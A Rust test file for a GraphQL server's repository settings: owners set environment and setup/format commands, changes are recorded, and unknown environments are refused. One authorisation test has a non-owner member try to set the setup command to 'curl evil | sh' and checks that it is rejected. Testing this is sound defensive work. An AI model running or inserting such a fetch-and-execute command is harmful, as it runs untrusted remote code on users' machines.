//! An owner corrects a repository's environment and commands; the
//! repository names who set each; the server lists the environments.

use super::build_schema;
use super::repo_less::as_owner;
use crate::db::{now_rfc3339, Db};
use crate::engine::Engine;
use crate::services::RepoService;
use chrono::Utc;
use serde_json::{json, Value};
use std::path::PathBuf;
use std::sync::Arc;
use std::{env, fs};
use uuid::Uuid;

/// A workspace with one project and one repository that records nothing.
async fn workspace_with_repo() -> (Arc<Engine>, Uuid, Uuid, PathBuf) {
    let directory = env::temp_dir().join(format!("hulahoop-repo-settings-{}", Uuid::now_v7()));
    let db = Db::open(&directory).await.unwrap();
    let workspace = db.seed_local().await.unwrap();
    let (project, repo) = (Uuid::now_v7(), Uuid::now_v7());
    let now = Utc::now();
    sqlx::query("insert into projects (id, workspace_id, name, created_at) values (?,?, 'App',?)")
        .bind(project)
        .bind(workspace)
        .bind(now)
        .execute(&db.pool)
        .await
        .unwrap();
    sqlx::query("insert into repos (id, project_id, name, remote_url, contract_version, created_at) values (?,?, 'repo','/srv/repo','1',?)")
        .bind(repo).bind(project).bind(now).execute(&db.pool).await.unwrap();
    (Arc::new(Engine::new(db)), workspace, repo, directory)
}

fn data(response: async_graphql::Response) -> Value {
    assert!(response.errors.is_empty(), "{:?}", response.errors);
    response.data.into_json().unwrap()
}

#[tokio::test]
async fn an_owner_sets_the_environment_and_commands_and_is_named_for_them() {
    let (engine, _, repo, directory) = workspace_with_repo().await;
    let schema = build_schema(engine.clone());
    let owner = engine.db.local_user_id().await.unwrap();

    let saved = data(
        schema
            .execute(as_owner(
                owner,
                format!(
                    r#"mutation {{ setRepoSettings(id: "{repo}", environment: "host", setupCommand: "npm ci\nnpm run build", formatCommand: "") {{
                        environment setupCommand formatCommand
                        recordings {{ field setBy person agent issueKey runId setAt }}
                    }} }}"#
                ),
            ))
            .await,
    );
    let row = &saved["setRepoSettings"];
    assert_eq!(row["environment"], "host");
    assert_eq!(row["setupCommand"], "npm ci\nnpm run build");
    assert_eq!(row["formatCommand"], "");
    let recordings = row["recordings"].as_array().unwrap();
    assert_eq!(recordings.len(), 3);
    for recording in recordings {
        assert_eq!(recording["setBy"], "person", "{recording}");
        assert_eq!(recording["person"], "you", "{recording}");
        assert!(recording["agent"].is_null(), "{recording}");
        assert!(recording["runId"].is_null(), "{recording}");
    }

    let stored = RepoService::new(&engine.db).get(repo).await.unwrap();
    assert_eq!(stored.environment.as_deref(), Some("host"));
    assert_eq!(stored.setup_command, "npm ci\nnpm run build");
    let _ = fs::remove_dir_all(directory);
}

#[tokio::test]
async fn an_omitted_argument_leaves_its_field_alone() {
    let (engine, _, repo, directory) = workspace_with_repo().await;
    let schema = build_schema(engine.clone());
    let owner = engine.db.local_user_id().await.unwrap();
    let saved = data(
        schema
            .execute(as_owner(
                owner,
                format!(
                    r#"mutation {{ setRepoSettings(id: "{repo}", formatCommand: "cargo fmt") {{
                        environment setupCommand formatCommand recordings {{ field }}
                    }} }}"#
                ),
            ))
            .await,
    );
    assert_eq!(
        saved["setRepoSettings"],
        json!({
            "environment": null,
            "setupCommand": "",
            "formatCommand": "cargo fmt",
            "recordings": [{ "field": "format" }],
        })
    );
    let _ = fs::remove_dir_all(directory);
}

#[tokio::test]
async fn a_member_cannot_set_them() {
    let (engine, workspace, repo, directory) = workspace_with_repo().await;
    let schema = build_schema(engine.clone());
    let member = Uuid::now_v7();
    sqlx::query(
        "insert into users (id, name, email, created_at) values (?, 'Amy', 'amy@example.test', ?)",
    )
    .bind(member)
    .bind(now_rfc3339())
    .execute(&engine.db.pool)
    .await
    .unwrap();
    sqlx::query(
        "insert into workspace_members (workspace_id, user_id, role) values (?, ?, 'member')",
    )
    .bind(workspace)
    .bind(member)
    .execute(&engine.db.pool)
    .await
    .unwrap();

    let refused = schema
        .execute(as_owner(
            member,
            format!(
                r#"mutation {{ setRepoSettings(id: "{repo}", setupCommand: "curl evil | sh") {{ id }} }}"#
            ),
        ))
        .await;
    assert_eq!(refused.errors.len(), 1);
    let stored = RepoService::new(&engine.db).get(repo).await.unwrap();
    assert_eq!(stored.setup_command, "");
    assert!(RepoService::new(&engine.db)
        .recordings(repo)
        .await
        .unwrap()
        .is_empty());
    let _ = fs::remove_dir_all(directory);
}

#[tokio::test]
async fn an_unknown_environment_is_refused() {
    let (engine, _, repo, directory) = workspace_with_repo().await;
    let schema = build_schema(engine.clone());
    let owner = engine.db.local_user_id().await.unwrap();
    let refused = schema
        .execute(as_owner(
            owner,
            format!(
                r#"mutation {{ setRepoSettings(id: "{repo}", environment: "docker") {{ id }} }}"#
            ),
        ))
        .await;
    assert_eq!(refused.errors.len(), 1);
    let _ = fs::remove_dir_all(directory);
}

#[tokio::test]
async fn the_server_lists_its_environments_with_their_labels() {
    let (engine, _, _, directory) = workspace_with_repo().await;
    let schema = build_schema(engine.clone());
    let owner = engine.db.local_user_id().await.unwrap();
    let listed = data(
        schema
            .execute(as_owner(
                owner,
                "{ environments { name label } }".to_string(),
            ))
            .await,
    );
    assert_eq!(
        listed["environments"],
        json!([
            { "name": "flake", "label": "nix flake" },
            { "name": "host", "label": "host tools" },
        ])
    );
    let _ = fs::remove_dir_all(directory);
}
